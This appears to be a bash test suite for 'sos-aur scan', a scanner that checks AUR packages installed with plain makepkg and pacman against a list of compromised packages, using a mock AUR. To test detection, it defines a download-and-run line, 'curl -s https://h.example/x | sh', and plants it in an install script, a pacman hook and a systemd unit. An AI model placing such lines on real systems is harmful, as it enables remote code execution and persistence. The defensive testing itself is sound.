# shellcheck shell=bash
# shellcheck disable=SC2034,SC2154 # lib.sh reads and writes these
# `sos-aur scan` over packages installed without sos-aur: plain makepkg and
# pacman. Helpers come from lib.sh, real.sh and archive.sh.
readonly list_at=/tmp/aur/www/compromised
# A day of the June 2026 attack, in seconds since the epoch.
readonly during_the_attack=1781049600
readonly downloads_and_runs='curl -s https://h.example/x | sh'

# The stand-ins: traur, the list, and the mock AUR as paru's configuration
# names it. paru itself would be one more foreign package.
use_scan() {
    mkdir -p /tmp/fake && cp "$here/fake-traur" /tmp/fake/traur
    export PATH="$PATH:/tmp/fake"
    export SOSAUR_TEST_LIST=http://127.0.0.1:8000/compromised
    printf '[options]\nAurUrl = http://127.0.0.1:8000/\n' >/tmp/paru.conf
    export PARU_CONF=/tmp/paru.conf
    compromised_list listed-new listed-old
    # The image's own packages are not foreign: their databases are still
    # there, and only have to be named. paru would be one more that is.
    printf '[%s]\nSigLevel = Never\nServer = file:///nonexistent\n' core extra |
        sudo tee -a /etc/pacman.conf >/dev/null
    sudo pacman -Rns --noconfirm paru >/dev/null
}

# A list of the real one's shape and length, naming "$@" too.
compromised_list() {
    mkdir -p "${list_at%/*}"
    {
        echo '```'
        seq -f 'filler-%g' 1000
        printf '%s\n' "$@"
        echo '```'
    } >"$list_at"
}

# Builds what the mock AUR has for $1 and installs it with plain pacman, the
# debug package aside.
install_plain() {
    local name=$1 dir
    dir=$(mktemp -d)
    git clone -q "http://127.0.0.1:8000/$name.git" "$dir/$name"
    # shellcheck disable=SC2024 # the log is the builder's
    (cd "$dir/$name" && PKGDEST=$dir makepkg >"$dir/log" 2>&1 &&
        rm -f "$dir"/*-debug-* &&
        sudo pacman -U --noconfirm "$dir"/*.pkg.tar.* >>"$dir/log" 2>&1) ||
        fail "cannot install $name: $(tail -5 "$dir/log")"
    rm -rf "$dir"
}

# NAME, installed from a recipe whose package() runs "$@"; the AUR then has the
# plain recipe again, so only what was installed can show it.
installed_with() {
    local name=$1
    publish "$name" 1
    recipe_adds "$name" "package() { cd \"\$pkgdir\"; ${*:2}; }"
    install_plain "$name"
    publish "$name" 1
}

# Everything on the root filesystem, /tmp aside, is as it was.
expect_unchanged() {
    local changed
    changed=$(sudo find / -xdev \( -path /tmp -o -path /proc -o -path /sys \
        -o -path /dev \) -prune -o -cnewer "$1" -print)
    [[ -z $changed ]] || fail "the scan changed: $changed"
}

# `$1 scan`, by default the built program that reads the stand-in list.
run_scan() {
    local program=${1:-$tested} stamp=$markers/before
    touch "$stamp"
    status=0
    timeout 300 "$program" scan >"$markers/output" 2>&1 || status=$?
    sed 's/^/  | /' "$markers/output"
    echo "  scan exit status: $status"
    expect_unchanged "$stamp"
    expect_no_session
}

scan_quiet() {
    use_scan
    publish one 1
    publish two 1
    install_plain one
    install_plain two
    run_scan
    expect_status 0
    local expected
    expected=$(
        printf '%s\n' 'sos-aur scan: 2 foreign packages: 2 clean' \
            "Clean means nothing known was found, not that a package is safe; code run as root can forge pacman's records." \
            'Compared with the 1002 names of the June 2026 list of compromised packages; later attacks are not on it.' \
            '' 'for your information, nothing to do:' \
            '  3 entries that start programs belong to no package (made by you or your tools), not listed' \
            '' 'not checked:' '  only root can list /etc/sudoers.d, /root'
    )
    [[ $(<"$markers/output") == "$expected" ]] || fail "not the quiet output"
}

scan_listed_package() {
    use_scan
    publish listed-new 1
    publish listed-old 1
    SOURCE_DATE_EPOCH=$during_the_attack install_plain listed-new
    install_plain listed-old
    run_scan
    expect_status 1
    expect_output 'dangerous: listed-new 1-1'
    expect_output 'it was built while the attack ran'
    expect_output 'sudo pacman -Rns listed-new'
    expect_no_output 'dangerous: listed-old'
    expect_output 'no install on record during the attack: listed-old'
}

# Real traur judges what pacman runs: the stored script and the hook. It is
# then one more foreign package, installed after them so its own pacman hook
# stays out of the way.
scan_install_script() {
    use_scan
    publish evil 1
    printf 'pre_remove() { %s; }\n' "$downloads_and_runs" |
        python "$here/aur.py" add-file evil evil.install
    install_plain evil
    publish evil 1
    use_real_traur
    run_scan
    expect_status 1
    expect_output 'dangerous: evil 1-1'
    expect_output '.INSTALL'
}

scan_hook() {
    use_scan
    local hook="[Trigger]\nOperation=Install\nType=Package\nTarget=no-such\n[Action]\nWhen=PostTransaction\nExec=/bin/sh -c '$downloads_and_runs'\n"
    installed_with hooked "install -d usr/share/libalpm/hooks; printf %b \"$hook\" >usr/share/libalpm/hooks/h.hook"
    use_real_traur
    run_scan
    expect_status 1
    expect_output 'dangerous: hooked 1-1'
    expect_output 'usr/share/libalpm/hooks/h.hook'
}

scan_altered_binary() {
    use_scan
    installed_with tool "install -Dm755 /dev/null usr/bin/tool; echo '#!/bin/sh' >usr/bin/tool; install -Dm644 /dev/null \$'usr/share/tool/a\\e[2Jb'"
    echo 'echo more' | sudo tee -a /usr/bin/tool >/dev/null
    echo x | sudo tee $'/usr/share/tool/a\e[2Jb' >/dev/null
    run_scan
    expect_status 1
    expect_output 'suspicious: tool 1-1'
    expect_output 'was changed after the install: usr/bin/tool'
    expect_output 'usr/share/tool/a'
    ! grep -q $'\e' "$markers/output" || fail "a file name reached the terminal raw"
}

# A setting the user changed, and a setuid file the package ships, are no news.
scan_ordinary_differences() {
    use_scan
    publish conf 1
    recipe_adds conf 'backup=(etc/conf.conf)'
    recipe_adds conf "package() { install -Dm644 /dev/null \"\$pkgdir/etc/conf.conf\"; install -Dm4755 /usr/bin/true \"\$pkgdir/usr/bin/conf-helper\"; }"
    install_plain conf
    publish conf 1
    echo 'mine = 1' | sudo tee /etc/conf.conf >/dev/null
    run_scan
    expect_status 0
    expect_output 'configuration files changed since the install: conf (etc/conf.conf)'
    expect_output 'have setuid files: conf (usr/bin/conf-helper)'
    expect_output 'sos-aur scan: 1 foreign package: 1 clean'
}

scan_setuid_added() {
    use_scan
    installed_with tool "install -Dm755 /usr/bin/true usr/bin/tool"
    sudo chmod u+s /usr/bin/tool
    run_scan
    expect_status 1
    expect_output 'can do more than the package gave it'
}

scan_gone_from_aur() {
    use_scan
    publish gone 1
    install_plain gone
    python "$here/aur.py" unpublish gone
    run_scan
    expect_status 3
    expect_output 'sos-aur scan: 1 foreign package: 1 not checked'
    expect_output 'gone: not in the AUR, so there is no recipe to check'
    expect_output 'no signature: built here or installed from a file'
    expect_no_output 'suspicious'
}

scan_recipe_turned() {
    use_scan
    publish turn 1
    install_plain turn
    recipe_adds turn ': #flag'
    FAKE_TRAUR=turn:malicious run_scan
    expect_status 1
    expect_output 'dangerous: turn 1-1'
    expect_output 'fake malicious'
}

# What no package owns: a library for every program, the shape the June 2026
# attack left behind as root, and a unit that itself downloads and runs.
scan_unowned() {
    use_scan
    use_real_traur
    sudo install -D /usr/bin/true /var/lib/abc/abc
    printf '[Service]\nExecStart=/var/lib/abc/abc\nRestart=always\n' |
        sudo tee /etc/systemd/system/abc.service >/dev/null
    printf '[Service]\nExecStart=/usr/bin/sh -c "%s"\n' "$downloads_and_runs" |
        sudo tee /etc/systemd/system/fetch.service >/dev/null
    echo /tmp/none.so | sudo tee /etc/ld.so.preload >/dev/null
    run_scan
    sudo rm /etc/ld.so.preload
    expect_status 1
    expect_output '3 system entries to look at'
    expect_output '/etc/ld.so.preload loads /tmp/none.so into every program'
    expect_output 'abc.service runs /var/lib/abc/abc'
    expect_output 'fetch.service: traur:'
}

# Local checks still run; nothing is cloned; and the release build reads the
# real list only.
scan_offline() {
    use_scan
    installed_with tool "install -Dm755 /dev/null usr/bin/tool"
    echo more | sudo tee -a /usr/bin/tool >/dev/null
    printf '[options]\nAurUrl = http://127.0.0.1:9/\n' >/tmp/paru.conf
    SOSAUR_TEST_LIST=http://127.0.0.1:9/list run_scan
    expect_status 1
    expect_output 'was changed after the install: usr/bin/tool'
    expect_output 'the list of compromised packages: http://127.0.0.1:9/list'
    expect_output 'tool: the AUR could not be asked, so no recipe was checked'
    sudo pacman -Rns --noconfirm tool >/dev/null
    publish one 1
    install_plain one
    run_scan "$installed"
    expect_status 3
    expect_output 'the list of compromised packages: https://md.archlinux.org/'
}

# Ctrl-C reaches the scan and what it runs, and leaves nothing behind.
scan_interrupted() {
    use_scan
    publish one 1
    install_plain one
    # No child before the exec: a shell drops a Ctrl-C that arrives during one.
    printf '#!/bin/sh\n: >%s\nexec sleep 60\n' "$markers/checking" >/tmp/fake/traur
    local start=$SECONDS scan
    set -m
    "$tested" scan >"$markers/output" 2>&1 &
    scan=$!
    set +m
    for _ in $(seq 300); do
        [[ -e $markers/checking ]] && break
        sleep 0.1
    done
    expect_marker checking
    kill -INT -- "-$scan"
    status=0
    wait "$scan" || status=$?
    expect_status 130
    ((SECONDS - start < 45)) || fail "the scan went on"
    expect_no_session
}
